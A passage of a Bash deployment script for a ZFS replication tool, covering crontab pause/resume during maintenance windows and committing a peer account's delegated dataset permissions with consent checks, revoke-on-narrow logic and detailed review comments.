        if [ "$FULLCRON_MODE" -eq 1 ]; then
            do_pause_one "$user" || rc=1
        else
            do_pause_blocks_one "$user" || rc=1
        fi
    done < <(pause_targets)
    return "$rc"
}

# --fullcron variant: restores the WHOLE crontab from PAUSE_STATE_DIR, see
# do_resume_blocks_one below for the default that undoes a block-mode pause.
# REV-20260803-036 F3: `grep -qF "$PAUSE_MARKER"` only proved the marker text
# occurred SOMEWHERE in the crontab -- a placeholder with an emergency job
# appended during the window still contained it, and the old code then
# silently discarded that line by installing the saved pre-pause crontab over
# it. The check is now byte-exact against the placeholder text saved
# alongside the state at pause time (F1's ph_state), not a substring search.
# REV-20261206-B02 F2 (design 2d75c732): a resume makes paused jobs run again, so it takes the
# cross-account inventory lock BEFORE the per-account lock, and lib-cron's cron_write refuses a
# job another account holds. A refusal writes nothing: the paused lines and the saved state stay.
do_resume_one() {   # <user>
    cron_inventory_lock || { warn "$1: $CRON_ERR -- nothing resumed, the saved pause state is kept"; return 1; }
    local _rc=0
    do_resume_one_locked "$@" || _rc=$?
    cron_inventory_unlock
    return "$_rc"
}
do_resume_one_locked() {   # <user>  -> 0 resumed, 1 nothing to resume or failed
    local user="$1" state; state=$(pause_state_path "$user")
    local ph_state; ph_state=$(pause_placeholder_path "$user")
    [ -e "$state" ] || { warn "$user: nothing paused (no saved state at $state)"; return 1; }
    cron_lock_acquire "$user" || { warn "$user: $CRON_ERR"; return 1; }
    local cur; cur=$(mktemp) || { warn "$user: mktemp failed"; cron_lock_release "$user"; return 1; }
    if ! cron_read "$user" "$cur"; then
        warn "$user: $CRON_ERR"; rm -f "$cur"; cron_lock_release "$user"; return 1
    fi
    if [ ! -e "$ph_state" ] || ! cmp -s "$cur" "$ph_state"; then
        warn "$user: the current crontab is not byte-for-byte the exact placeholder --pause wrote -- refusing to overwrite what may be a manual edit made during the maintenance window. The saved pre-pause state is still at $state; compare manually, then either restore it yourself or remove it once you are sure it is no longer needed."
        rm -f "$cur"; cron_lock_release "$user"; return 1
    fi
    if ! cron_markers_valid "$state"; then
        warn "$user: saved pre-pause crontab at $state fails marker validation ($CRON_ERR) -- refusing to restore a broken layout, resolve manually"
        rm -f "$cur"; cron_lock_release "$user"; return 1
    fi
    if ! cron_write "$user" "$state"; then
        warn "$user: $CRON_ERR -- saved state left in place at $state, nothing was lost"
        rm -f "$cur"; cron_lock_release "$user"; return 1
    fi
    rm -f "$cur"
    cron_lock_release "$user"
    rm -f "$state" "$ph_state"
    log "$user: crontab resumed from the saved pre-pause state"
    return 0
}

# Undo do_pause_blocks_one in <user>'s crontab: every block whose body still
# starts with $PAUSE_BLOCK_MARKER gets that header line dropped and the
# per-line prefix stripped back off. A block that does not start with the
# marker is left completely alone -- it was never paused, or --fullcron
# replaced the whole crontab instead (in which case there are no `# BEGIN`
# lines here at all and this is a silent no-op, which is correct: do_resume
# below already tries the --fullcron restore for this user separately).
#
# A pass-through line during the loop (something inside the paused block that
# does NOT carry the prefix) means it was added by hand during the window --
# kept as-is rather than dropped, and reported, so a maintenance edit made
# while backups were off never silently vanishes on resume.
#
# REV-20260803-036 F2: same single-commit rebuild as do_pause_blocks_one --
# every block is rendered locally and the live crontab is replaced exactly
# once, through cron_replace_all_impl, so a later block's failure can never
# leave an earlier one resumed and the live crontab in a mixed state.
# -> 0 at least one block resumed, 1 nothing to resume/error
do_resume_blocks_one() {   # <user>
    # Nothing paused in blocks = nothing to resume, and no lock to take (a host whose lock is not
    # usable must not report "nothing resumed" for every account that was never paused).
    # (No mktemp here: the pause suite counts mktemp calls. An unreadable crontab falls through to
    # the locked path, which reports it.)
    local _c _rc=0
    if cron_is_self "$1"; then _c=$(crontab -l 2>/dev/null) || _rc=$?
    else _c=$(crontab -u "$1" -l 2>/dev/null) || _rc=$?; fi
    if [ "$_rc" -eq 0 ] && ! grep -q "^${PAUSE_BLOCK_MARKER}" <<< "$_c"; then return 1; fi
    cron_inventory_lock || { warn "$1: $CRON_ERR -- nothing resumed, the paused blocks are kept"; return 1; }
    local _rc=0
    do_resume_blocks_one_locked "$@" || _rc=$?
    cron_inventory_unlock
    return "$_rc"
}
do_resume_blocks_one_locked() {   # <user>
    local user="$1"
    cron_lock_acquire "$user" || { warn "$user: $CRON_ERR"; return 1; }
    local cur; cur=$(mktemp) || { warn "$user: mktemp failed"; cron_lock_release "$user"; return 1; }
    if ! cron_read "$user" "$cur"; then
        warn "$user: $CRON_ERR"; rm -f "$cur"; cron_lock_release "$user"; return 1
    fi
    if ! cron_markers_valid "$cur"; then
        warn "$user: crontab markers are malformed ($CRON_ERR) -- refusing to resume, resolve manually"
        rm -f "$cur"; cron_lock_release "$user"; return 1
    fi
    local names; names=$(pause_known_names "$(cron_block_names_present "$cur")")
    local name count=0 first newbody staged kept
    for name in $names; do
        if ! cron_block_locate "$cur" "$name"; then
            warn "$user/$name: $CRON_ERR"; rm -f "$cur"; cron_lock_release "$user"; return 1
        fi
        [ "$CRON_B" -gt 0 ] || continue
        [ "$CRON_E" -gt $((CRON_B + 1)) ] || continue
        first=$(sed -n "$((CRON_B + 1))p" "$cur")
        case "$first" in
            "$PAUSE_BLOCK_MARKER"*) : ;;
            *) continue ;;   # not paused by us -- leave it alone
        esac
        newbody=$(mktemp) || { warn "$user/$name: mktemp failed"; rm -f "$cur"; cron_lock_release "$user"; return 1; }
        kept=0
        while IFS= read -r l; do
            case "$l" in
                "$PAUSE_LINE_PREFIX"*) printf '%s\n' "${l#"$PAUSE_LINE_PREFIX"}" ;;
                *) printf '%s\n' "$l"; kept=$((kept + 1)) ;;
            esac
        done < <(sed -n "$((CRON_B + 2)),$((CRON_E - 1))p" "$cur") > "$newbody"
        # A "kept" line came from an operator's hand-edit during the pause
        # window (see above), not from our own prefixing -- it could in
        # principle be its own '# BEGIN'/'# END' line. cron_block_render does
        # not check that (only cron_block_install_impl normally does), so it
        # is checked explicitly here rather than risk staging a body that
        # makes the NEXT block's marker layout ambiguous.
        if ! cron_body_valid "$newbody"; then
            warn "$user/$name: could not stage resume: $CRON_ERR -- the paused block is left in place, nothing lost"
            rm -f "$newbody" "$cur"; cron_lock_release "$user"; return 1
        fi
        staged=$(mktemp) || { rm -f "$newbody" "$cur"; warn "$user/$name: mktemp failed"; cron_lock_release "$user"; return 1; }
        if ! cron_block_render "$cur" "$name" "$newbody" "$staged" ""; then
            warn "$user/$name: could not stage resume: $CRON_ERR -- the paused block is left in place, nothing lost"
            rm -f "$newbody" "$staged" "$cur"; cron_lock_release "$user"; return 1
        fi
        [ "$kept" -eq 0 ] || warn "$user/$name: kept $kept line(s) that were not ours -- looks like a manual edit made during the pause window"
        log "$user/$name: staged for resume"
        rm -f "$newbody" "$cur"
        cur="$staged"
        count=$((count + 1))
    done
    if [ "$count" -eq 0 ]; then
        rm -f "$cur"; cron_lock_release "$user"
        return 1
    fi
    if ! cron_replace_all_impl "$user" "$cur"; then
        warn "$user: could not commit the resume: $CRON_ERR -- the paused block(s) are left in place, nothing lost"
        rm -f "$cur"; cron_lock_release "$user"; return 1
    fi
    rm -f "$cur"
    cron_lock_release "$user"
    log "$user: resumed ($count block(s))"
    return 0
}

do_resume() {
    local f user rc=0 any=0 seen state
    while IFS= read -r user; do
        [ -n "$user" ] || continue
        state=$(pause_state_path "$user")
        if [ -e "$state" ]; then
            any=1
            do_resume_one "$user" || rc=1
        fi
        if do_resume_blocks_one "$user"; then
            any=1
        fi
    done < <(pause_targets)
    # A --fullcron pause survives even if --backup-user/detection would name a
    # different account by the time --resume runs (or the account is gone) --
    # its saved-state file is the only record of who was paused, so any file
    # pause_targets did not already cover above still gets a chance here.
    if [ -d "$PAUSE_STATE_DIR" ]; then
        seen=$(pause_targets)
        for f in "$PAUSE_STATE_DIR"/*.saved; do
            [ -e "$f" ] || continue
            user=$(basename "$f" .saved)
            printf '%s\n' "$seen" | grep_q -xF "$user" && continue
            any=1
            do_resume_one "$user" || rc=1
        done
    fi
    if [ "$any" -eq 0 ]; then
        warn "nothing paused -- no saved --fullcron state and no paused blocks found"
        return 1
    fi
    return "$rc"
}
# END --pause/--resume family -- test/pause/run.sh extracts everything from
# PAUSE_STATE_DIR down to this line and evals it. It used to end the extraction
# at `# do_revoke_old` instead, which worked only because that comment happened
# to sit immediately below; moving this family above the phases (2026-08-20)
# turned that adjacency into half the file. An explicit terminator says what
# was previously only true by accident.

# The dispatch sits HERE, above every phase, and not with the other sub-mode
# dispatches further down. Until 2026-08-20 it lived below them, so `--pause`
# and `--resume` ran the whole deployment first: nine phases, measured on a
# real run. Two of those phases WRITE cron lines, and lib-cron.sh correctly
# refuses to write into a paused block -- so `--resume` announced
#     could not install the auto-update cron line: ... this host would stop
#     picking up updates
# eight lines before resuming perfectly well. The guard was right and the
# alarm was false, which is the combination that teaches an operator to skim
# past '!!!'.
#
# A maintenance window is a crontab operation. It has no business pulling the
# repo, rewriting notify-fail.sh or reinstalling cron lines, so it now runs
# after argument validation and before anything that touches the host.
# Everything above this point is validation, constants and function
# definitions; nothing above mutates the machine.
if [ "$PAUSE_MODE" -eq 1 ]; then
    do_pause
    exit $?
fi
if [ "$RESUME_MODE" -eq 1 ]; then
    do_resume
    exit $?
fi

# SAME RULE, and the reviewer's F4 decision of 2026-08-26: committing a scope is
# a decision about PERMISSIONS. It has no business pulling the repo, rewriting
# notify-fail.sh or installing cron lines -- and until this moved it did all
# three, because the dispatch sat after the auto-pull phase, near the foot of the file.
#
# Measured that day: `deploy.sh --commit-scope=pve9`, run on a PRODUCTION host to
# answer a permission question, added `0 8 * * * check-pool-capacity.sh` to
# root's crontab. The line is harmless; an operator being surprised by it is not.
#
# Safe this early because do_commit_scope depends on nothing the phases build:
# it calls do_commit_scope_check (which reads the manifest and the scope file),
# then `zfs allow`. It needs root and zfs, and both are properties of the host,
# not of this script's provisioning.
#
# NOT changed here, and worth a separate decision: --draft-scope sits at that
# same late dispatch and has the same shape -- a scope decision that provisions
# nothing. --join is different: enrolling a host legitimately sets it up.
# ------------------------------------------------------------------------------
# MOVED HERE 2026-08-30, BECAUSE THE DISPATCH BELOW DID NOT WORK.
#
# Measured on pve2, a production host running main:
#
#     ./deploy.sh --commit-scope=nieistnieje
#     ./deploy.sh: line 3388: do_commit_scope: command not found
#
# bash defines functions as it reads, and these sat at ~5900, AFTER the
# dispatch. The 2026-08-26 move of --commit-scope before Phase 1 -- right in
# intent, so that answering a permission question stops pulling the repo and
# rewriting cron -- traded "provisions when it should not" for "does not run at
# all". Nothing caught it because --join reaches do_commit_scope from its own
# dispatch at the foot of the file, where the definition already exists, so
# every enrolment kept working.
#
# --leave came with them and for the same reason. It ran behind all seven
# phases, so tearing a relationship off a host PULLED THE REPO on the machine
# being torn down -- and a checkout sitting on a branch could not be left at
# all: "fatal: Not possible to fast-forward". Measured on pve9 the same day,
# and it hit remove-client too, which reaches --unpair the same way.
#
# What travels with them is COMMIT_SCOPE_HOLD_TAG and nothing else. The
# closure was computed rather than guessed (25 functions, 8 of them below the
# dispatch) and the only file-scope value they read from further down is that
# tag -- which decides whether a dataset is held before its grant is taken
# away, so moving the functions without it would have left it empty at call
# time. The PEER_JOIN_* names that look like globals are heredoc lines writing
# the manifest, not assignments.
# ------------------------------------------------------------------------------
# do_commit_scope -- the deliberate, separate act (U2) that grants a PULL
# peer's account exactly what the scope file at peer_scope_path selects.
# Runs do_commit_scope_check itself first for its manifest/role/as/parse
# preflight (the same function --commit-scope-check calls standalone, root-free,
# for the validate-only path), which leaves the result in
# COMMIT_SCOPE_MPATH/SFILE/ACCOUNT and SCOPE_ROOTS/etc for the rest of this to use.
#
# Permissions are granted per DATASET, never by granting the root and relying
# on zfs allow's inheritance to cover the rest: inheritance has no matching
# "deny", so an exclude_tree under an included root could not be honoured that
# way. Walking each root's actual descendants and testing scope_includes
# against them keeps exclusion simple at the cost of nothing new appearing
# until the next commit -- the same tradeoff every explicit dataset list in
# this project already makes.
# The same tag lib-zfs-snap.sh's acquire_inflight() uses (HOLD_TAG there),
# duplicated as a literal rather than sourcing lib-zfs-snap.sh -- deploy.sh
# deliberately does not (that library is the send/receive engine the
# transfer scripts source, not something the provisioning tool needs).
# Keep this in sync if that tag ever changes.
COMMIT_SCOPE_HOLD_TAG="zfssnapall_inflight"

# -> 0 held, 1 not held, 2 the snapshots or their holds could not be read (REV-20261021-164:
# an unreadable hold is not "no hold"). EVERY caller must tell 2 apart: in `if`/`elif`
# 2 is simply false, i.e. "not held" -- the reviewer's R1 on this very REV, where
# do_commit_scope's `elif` put an unreadable dataset on the revoke list.
commit_scope_dataset_held() {   # <dataset>
    local ds="$1" snap snaps h
    snaps="$(zfs list -H -o name -t snapshot -- "$ds" 2>/dev/null)" || return 2
    while IFS= read -r snap; do
        [ -n "$snap" ] || continue
        h="$(zfs holds -H -- "$snap" 2>/dev/null)" || return 2
        printf '%s\n' "$h" | awk '{print $2}' | grep_q -xF "$COMMIT_SCOPE_HOLD_TAG" && return 0
    done <<< "$snaps"
    return 1
}

# -> 0 exists, 1 does not exist on ZFS's own word ("dataset does not exist", LC_ALL=C),
# 2 unknown -- the read itself failed (permission, pool not imported, broken zfs).
# ZFS_READ_ERR holds the first line of the error. REV-20261021-164: an unreadable
# dataset is never a gone one.
zfs_ds_presence() {   # <dataset>
    local out
    ZFS_READ_ERR=""
    if out="$(LC_ALL=C zfs list -H -o name -- "$1" 2>&1)"; then return 0; fi
    ZFS_READ_ERR="${out%%$'\n'*}"
    case "$out" in *"dataset does not exist"*) return 1 ;; esac
    return 2
}

do_commit_scope() {
    local label="$1"
    do_commit_scope_check "$label"
    local mpath="$COMMIT_SCOPE_MPATH" sfile="$COMMIT_SCOPE_SFILE" account="$COMMIT_SCOPE_ACCOUNT"
    # do_commit_scope_check sourced the manifest, so a PRIOR commit's list (if
    # any) is already in scope here, before this run's write below replaces it.
    local prior_datasets="${PEER_JOIN_GRANTED_DATASETS:-}"

    # REV-20260804-040: the durable UID binding --leave needs to revoke
    # correctly after the account name may be gone. Verified/captured HERE,
    # before any grant, because this is the one point a live account is
    # guaranteed present (do_commit_scope_check already required it) --
    # --leave, running later and possibly after the account is long gone,
    # has no such guarantee and must never guess.
    if [ "$account" != root ] && id "$account" >/dev/null 2>&1; then
        local live_uid; live_uid=$(id -u "$account")
        if [ -n "${PEER_JOIN_ACCOUNT_UID:-}" ]; then
            [ "$live_uid" = "$PEER_JOIN_ACCOUNT_UID" ] \
                || die "refusing to grant: account '$account' is uid $live_uid, but the manifest for '$label' recorded uid $PEER_JOIN_ACCOUNT_UID at join time -- name/uid drift (account recreated under the same name?) is a collision signal, not something to grant through. Resolve manually: confirm which uid actually owns this relationship, fix the manifest, then retry."
        else
            # Legacy manifest (joined before this field existed) -- capture
            # now, while the account is confirmed live, rather than leaving
            # --leave to face a missing account with nothing recorded.
            grep -v '^PEER_JOIN_ACCOUNT_UID=' "$mpath" > "${mpath}.tmp"
            printf 'PEER_JOIN_ACCOUNT_UID="%s"\n' "$live_uid" >> "${mpath}.tmp"
            mv "${mpath}.tmp" "$mpath"
            chmod 0600 "$mpath"
            PEER_JOIN_ACCOUNT_UID="$live_uid"
            log "recorded uid $live_uid for account '$account' in the manifest (legacy relationship, joined before this field existed)"
        fi
    fi

    # Same enumerator the consent preview used. It was a separate loop here
    # until REV #117 F2: the preview skipped an unreadable root and showed a
    # smaller number, this loop skipped it too but was free to find it again on
    # a retry, and nothing compared the two. Fail-closed now lives in one place.
    local -a granted=()
    local ds _cs_listing
    _cs_listing=$(join_scope_enumerate "$sfile") || die "refusing to grant: $_cs_listing"
    while IFS= read -r ds; do [ -n "$ds" ] && granted+=("$ds"); done <<< "$_cs_listing"

    # THE BINDING. Set by guided_join_scope from the exact figures the operator
    # was shown and typed back. Checked here, before the first zfs allow, so a
    # pool that changed between the question and the answer -- a dataset
    # created, a root vanishing, a transient read that under-reported -- stops
    # the grant instead of quietly widening it. Absent when --commit-scope is
    # driven directly, which has no preview to bind to.
    if [ -n "${JOIN_ACCEPTED_COUNT:-}" ]; then
        if [ "${#granted[@]}" != "$JOIN_ACCEPTED_COUNT" ]; then
            die "refusing to grant: the operator accepted $JOIN_ACCEPTED_COUNT dataset(s), but ${#granted[@]} are selected now. The pool changed between the consent prompt and the grant. Re-run the join so the number shown is the number granted."
        fi
        if [ "$_cs_listing" != "${JOIN_ACCEPTED_SET:-}" ]; then
            die "refusing to grant: the selected datasets are not the ones the operator accepted, even though the count matches. Something was created and something removed between the consent prompt and the grant. Re-run the join."
        fi
    fi

    # ENROLMENT-AGREED-2026-08-02 U2: finalization is the deliberate act, and
    # the diff it shows is against what is granted TODAY (the manifest's
    # prior list), not the file's previous edit -- after a third edit nobody
    # remembers which version last went out. So the WHOLE plan (grant,
    # revoke, and revoke candidates a hold defers) is computed and printed
    # BEFORE any zfs command runs, not discovered log line by log line as
    # the loop below executes it.
    local -a prior=() revoke_clean=() revoke_held=() revoke_gone=()
    # shellcheck disable=SC2206
    [ -n "$prior_datasets" ] && prior=($prior_datasets)
    local p prc hrc
    for p in "${prior[@]:-}"; do
        [ -n "$p" ] || continue
        case " ${granted[*]:-} " in *" $p "*) continue ;; esac
        # REV-20261021-164 R1: every status told apart, and an unreadable one stops the
        # run here -- still inside the plan, before the first zfs allow/unallow and
        # before the manifest's granted list is rewritten.
        prc=0; zfs_ds_presence "$p" || prc=$?
        case "$prc" in
            0) ;;
            1) revoke_gone+=("$p"); continue ;;
            *) die "refusing to commit the scope for '$label': could not tell whether $p (granted last time) still exists (zfs list: $ZFS_READ_ERR) -- an unreadable dataset is not a gone one, and dropping it would forget a live grant. No grant or revoke was made; fix the zfs read and re-run." ;;
        esac
        hrc=0; commit_scope_dataset_held "$p" || hrc=$?
        case "$hrc" in
            0) revoke_held+=("$p") ;;
            1) revoke_clean+=("$p") ;;
            *) die "refusing to commit the scope for '$label': could not read the snapshots or transfer holds of $p (granted last time) -- an unreadable hold is not 'no hold', and revoking now could strand an in-flight transfer. No grant or revoke was made; fix the zfs read and re-run." ;;
        esac
    done

    log "commit-scope plan for '$label' ($account):"
    log "  grant:  ${granted[*]}"
    [ "${#revoke_clean[@]}" -gt 0 ] && log "  revoke: ${revoke_clean[*]}"
    [ "${#revoke_held[@]}" -gt 0 ] && log "  left granted, in-flight transfer hold ($COMMIT_SCOPE_HOLD_TAG): ${revoke_held[*]}"
    [ "${#revoke_gone[@]}" -gt 0 ] && log "  already gone from this host, dropping from the record: ${revoke_gone[*]}"

    # `mount` is in this list for a non-obvious reason: ZFS delegation requires
    # the mount ability to DESTROY a snapshot (zfs-allow(8): "destroy ... Must
    # also have the mount ability"), not to mount anything. Found live
    # 2026-08-17 (lab3): the delegated source prune failed every run with
    # 'cannot destroy snapshots: permission denied' while `zfs allow` showed
    # destroy plainly granted -- the missing letter was mount.
    local perms="snapshot,destroy,mount,send,hold,release,bookmark"
    for ds in "${granted[@]}"; do
        zfs allow -u "$account" "$perms" -- "$ds" || die "zfs allow failed for $ds"
        log "delegated ($perms) on $ds to $account"
    done

    # Slice 3 (REV-20260802-033 U3): revoke-on-narrow, bounded strictly by
    # what THIS relationship's own manifest recorded as granted last time --
    # never by what `zfs allow` happens to show for the account now. A
    # dataset is only ever a revoke CANDIDATE if it appears in that recorded
    # list, so a foreign grant (another peer, an older deployment, a manual
    # job) on a dataset this scope file never selected is never even looked
    # at, let alone touched -- it was never a candidate, not spared after
    # consideration.
    local -a still_granted=("${granted[@]}")
    for ds in "${revoke_gone[@]:-}"; do
        [ -n "$ds" ] || continue
        log "revoke-on-narrow: $ds no longer exists on this host -- nothing to revoke"
    done
    for ds in "${revoke_held[@]:-}"; do
        [ -n "$ds" ] || continue
        warn "revoke-on-narrow: $ds has an in-flight transfer hold ($COMMIT_SCOPE_HOLD_TAG) -- refusing to revoke mid-transfer. Left granted; re-run --commit-scope=$label once the transfer completes to finish narrowing."
        still_granted+=("$ds")
    done
    for ds in "${revoke_clean[@]:-}"; do
        [ -n "$ds" ] || continue
        if zfs unallow -u "$account" "$perms" -- "$ds" 2>/dev/null; then
            log "revoke-on-narrow: revoked ($perms) on $ds from $account -- no longer in scope for '$label'"
        else
            warn "revoke-on-narrow: could not revoke $account's grant on $ds -- left as-is, resolve manually"
            still_granted+=("$ds")
        fi
    done

    # Same list, so the quiesce scope cannot drift from the replication scope
    # -- identical reasoning to the pre-slice-2 code this replaces. Uses
    # still_granted, not granted: a dataset held back from revoke above keeps
    # its quiesce grant too, for the same reason it keeps its ZFS permission.
    # The invariant above is only kept if this branch also looks at what is
    # ALREADY on disk. A grant made by an earlier run does not disappear because
    # a later --commit-scope was typed without --allow-quiesce, so the old `else`
    # said two false things at once: that quiesce is not granted, and that remote
    # quiesce will refuse -- while the sudoers rule and the whitelist both stood.
    # Worse, the whitelist kept naming datasets this very run had just REVOKED,
    # so the account could still freeze guests whose disks live on a dataset it
    # is no longer allowed to replicate. That is the drift this comment says
    # cannot happen (measured on pve9b, 2026-09-20: scope narrowed from a,b to a,
    # `zfs allow hdd/rs/b` empty, whitelist still listing hdd/rs/b).
    #
    # So: an existing grant is KEPT -- narrowing the replication scope is not a
    # request to take the freeze permission away -- but it is re-written to this
    # scope, and the operator is told what it now covers and how to remove it.
    #
    # AND ITS RETURN STATUS IS CHECKED, in both branches (REV-20260920-145).
    # `deploy.sh` runs under `set -uo pipefail`, NOT `set -e`, so an unchecked
    # call is simply walked past: the first version of this branch printed "its
    # whitelist now matches this scope exactly", replaced
    # PEER_JOIN_GRANTED_DATASETS, wrote the scope hash and returned 0 -- after a
    # failed update. install_quiesce_grant is transactional and RESTORES the
    # previous whitelist when it fails, so that run would have left the OLD,
    # WIDER freeze permission standing next to the narrowed replication grant:
    # exactly the drift this whole block exists to remove, now with the durable
    # record already saying the dataset is gone and no retry signal left. It is
    # the same mistake as REV-144 one layer down -- recording or ignoring a
    # failure is not handling it.
    #
    # FAIL-CLOSED, then stop. The freeze permission must never be wider than the
    # replication permission that accompanies it, and by this point the `zfs
    # unallow` above has already run. So on failure the grant is taken away
    # entirely (acceptance criterion 4's second option: "keep the quiesce grant
    # disabled until a retry completes") and nothing durable is written: no new
    # hash, no new PEER_JOIN_GRANTED_DATASETS, so the OLD record stays valid and
    # the same command retries safely.
    if [ "$ALLOW_QUIESCE" -eq 1 ]; then
        install_quiesce_grant "$account" "${still_granted[*]}" || quiesce_update_failed "$account" "$label"
    elif [ -e "/etc/sudoers.d/zfs-quiesce-$account" ] || [ -e "/etc/zfs-quiesce-allow/$account" ]; then
        log "guest quiesce was granted to $account by an earlier run and is KEPT (this run did not ask to change it)."
        install_quiesce_grant "$account" "${still_granted[*]}" || quiesce_update_failed "$account" "$label"
        log "its whitelist now matches this scope exactly: ${still_granted[*]:-(nothing)}. To take the freeze permission away entirely: deploy.sh --revoke-quiesce=$account"
    else
        log "guest quiesce NOT granted to $account -- remote quiesce (snapget -q) will refuse. Re-run --commit-scope=$label --allow-quiesce if this peer should be able to freeze guests here."
    fi

    # Recorded for the NEXT narrower commit: what this relationship grants as
    # of right now (still_granted), not what it merely selected this time
    # (granted) -- a dataset held back above must stay recorded as granted,
    # or the next commit would treat it as already gone and never retry the
    # revoke.
    grep -v '^PEER_JOIN_GRANTED_DATASETS=' "$mpath" > "${mpath}.tmp"
    printf 'PEER_JOIN_GRANTED_DATASETS="%s"\n' "${still_granted[*]}" >> "${mpath}.tmp"
    mv "${mpath}.tmp" "$mpath"
    chmod 0600 "$mpath"

    # ENROLMENT-AGREED-2026-08-02 T3: a hash instead of a second manifest. The
    # collector (slice 6) fetches this alongside the scope file and refuses
    # to generate/activate from a copy whose hash does not match -- proof
    # that what it just fetched is EXACTLY what was granted from, not an
    # edit made on the source after the last --commit-scope. World-readable
    # for the same reason the scope file itself is (REV-033 slice 4
    # follow-up): the collector reads it as its delegated account, not root.
    local hpath; hpath=$(peer_scope_granted_hash_path "$label")
    local digest; digest=$(sha256sum -- "$sfile" 2>/dev/null | awk '{print $1}')
    [ -n "$digest" ] || die "could not compute a sha256 of $sfile -- grant already committed, but the hash sidecar is missing. Re-run --commit-scope=$label to retry writing it"
    local htmp; htmp=$(mktemp) || die "mktemp failed"
    printf '%s\n' "$digest" > "$htmp"
    chmod 0644 "$htmp" 2>/dev/null
    mv -f "$htmp" "$hpath" || die "could not write $hpath"

    log "commit-scope complete for '$label': ${#granted[@]} dataset(s) granted to $account, ${#revoke_clean[@]} revoked, ${#revoke_held[@]} held back, ${#revoke_gone[@]} already gone"
}

join_scope_is_committed() {   # <label>
    local label="$1" sfile hfile want got
    sfile=$(peer_scope_path "$label")
    hfile=$(peer_scope_granted_hash_path "$label")
    [ -r "$sfile" ] && [ -r "$hfile" ] || return 1
    want=$(awk 'NR==1 {print; exit}' "$hfile" 2>/dev/null)
    got=$(sha256sum -- "$sfile" 2>/dev/null | awk '{print $1}')
    [ -n "$want" ] && [ "$want" = "$got" ]
}

join_scope_enumerate() {   # <scope file> -> deduplicated, sorted dataset names, one per line
    local sfile="$1" root ds listing
    if ! scope_read "$sfile" >/dev/null 2>&1; then
        printf 'scope file %s could not be read: %s' "$sfile" "${SCOPE_ERR:-unparseable}"
        return 1
    fi
    local -a out=()
    for root in "${SCOPE_ROOTS[@]}"; do
        if ! zfs list -H -o name -- "$root" >/dev/null 2>&1; then
            printf "scope root '%s' could not be read -- it does not exist on this host, or zfs list failed. Refusing rather than granting a scope nobody could measure; if the root is genuinely gone, edit it out of %s and retry." "$root" "$sfile"
            return 1
        fi
        # Captured, not piped from a process substitution: a `zfs list -r` that
        # dies half-way through a large pool used to end the loop with a short
        # answer and no error anywhere.
        listing=$(zfs list -H -o name -r -- "$root") || {
            printf "zfs list -r failed under scope root '%s' -- the scope cannot be measured, so it will not be granted" "$root"
            return 1
        }
        while IFS= read -r ds; do
            [ -n "$ds" ] || continue
            scope_includes "$ds" || continue
            case " ${out[*]:-} " in *" $ds "*) continue ;; esac
            out+=("$ds")
        done <<< "$listing"
    done
    if [ "${#out[@]}" -eq 0 ]; then
        printf 'scope file %s selects nothing that exists on this host -- nothing to grant' "$sfile"
        return 1
    fi
    printf '%s
' "${out[@]}" | LC_ALL=C sort
}

join_scope_summary() {   # <scope file> -> "<count> <guest-volume count> <bytes>"
    local sfile="$1" ds g=0 bytes=0 used listing
    listing=$(join_scope_enumerate "$sfile") || { printf '%s' "$listing"; return 1; }
    local -a sel=()
    while IFS= read -r ds; do [ -n "$ds" ] && sel+=("$ds"); done <<< "$listing"
    for ds in "${sel[@]}"; do
        case "${ds##*/}" in
            vm-[0-9]*-disk-*|vm-[0-9]*-cloudinit|subvol-[0-9]*-disk-*) g=$((g + 1)) ;;
        esac
        # A failed `zfs get used` used to become 0 and quietly shrink the total
        # the operator was shown. It is now a refusal like the rest.
        used=$(zfs get -Hp -o value used -- "$ds" 2>/dev/null) || {
            printf 'zfs get used failed for %s -- the size shown to the operator would understate the scope' "$ds"
            return 1
        }
        case "$used" in ''|*[!0-9]*)
            printf "zfs get used returned '%s' for %s -- refusing to present an unmeasured scope as a number" "$used" "$ds"
            return 1 ;;
        esac
        bytes=$((bytes + used))
    done
    printf '%s %s %s' "${#sel[@]}" "$g" "$bytes"
}

join_human_bytes() {   # <bytes>
    awk -v b="$1" 'BEGIN{
        split("B KiB MiB GiB TiB PiB", u, " "); i = 1
        while (b >= 1024 && i < 6) { b /= 1024; i++ }
        printf (i == 1 ? "%d %s" : "%.1f %s"), b, u[i]
    }'
}

guided_join_scope() {   # <label>
    local label="$1" sfile choice editor
    local _js_n _js_g _js_b _js_sum _js_set
    sfile=$(peer_scope_path "$label")

    if join_scope_is_committed "$label"; then
        log "scope for '$label' is already committed and byte-identical -- resuming join needs no further work"
        return 0
    fi
    # THE COLLECTOR SIGNS IT (U1, 2026-10-06). A --join run remotely by the
    # one-command enrolment has no terminal, so the consent question below
    # could only ever end in "join interrupted before scope acceptance" -- a
    # FATAL on every successful --grant-remotely run, after which the
    # collector printed "falling back to the manual steps" and then granted
    # the scope anyway. With JOIN_SCOPE_BY_COLLECTOR=1 the collector has said
    # it will write and commit the scope itself (exactly its request,
    # audited -- rux_grant_remotely), so this neither drafts nor asks nor
    # grants: it says so and leaves the scope to that step. Without the flag
    # nothing changes -- a human at this console still gives the consent.
    if [ "${JOIN_SCOPE_BY_COLLECTOR:-0}" = 1 ]; then
        JOIN_SCOPE_DEFERRED=1
        log "scope for '$label': written and committed by the collector itself (--grant-remotely, exactly its request, audited) -- nothing is granted and nothing is asked here"
        return 0
    fi
    if [ ! -e "$sfile" ]; then
        do_draft_scope "$label"
    else
        # THE DRAFT IS REUSED, SO IT MUST STILL ANSWER THE SAME QUESTION.
        #
        # Fail closed, and only in the direction that matters: a draft built
        # when the collector named nothing is a proposal covering the whole
        # estate, and reusing it against a request that names one dataset is
        # how a one-dataset ask turns into a nine-dataset grant with the
        # operator looking straight at both numbers. Refusing costs one command;
        # the alternative costs a delegated account rights over the host.
        # Only a PROVEN mismatch refuses. A missing sidecar means the draft
        # predates this check -- every host mid-join at upgrade time has one --
        # and turning that into a refusal would block work on evidence nobody
        # has. It is said out loud instead, next to the request line the
        # operator is already reading.
        local _want _had
        _want="${PEER_JOIN_DATASETS:-}${PEER_JOIN_REQUESTED:-}"
        if [ ! -r "$sfile.request" ]; then
            echo "!!! The scope draft $sfile predates the saving of the request, so it" >&2
            echo "!!! was NOT checked against what the collector asks for now." >&2
            echo "!!! Compare the list below with the 'Collector asked for:' line yourself." >&2
        else
        _had="$(cat "$sfile.request" 2>/dev/null)"
        if [ "$_had" != "$_want" ]; then
            echo "!!! The scope draft $sfile was made for a DIFFERENT request than the current one." >&2
            echo "!!!   draft was built for:       ${_had:-(nothing -- the host's whole estate)}" >&2
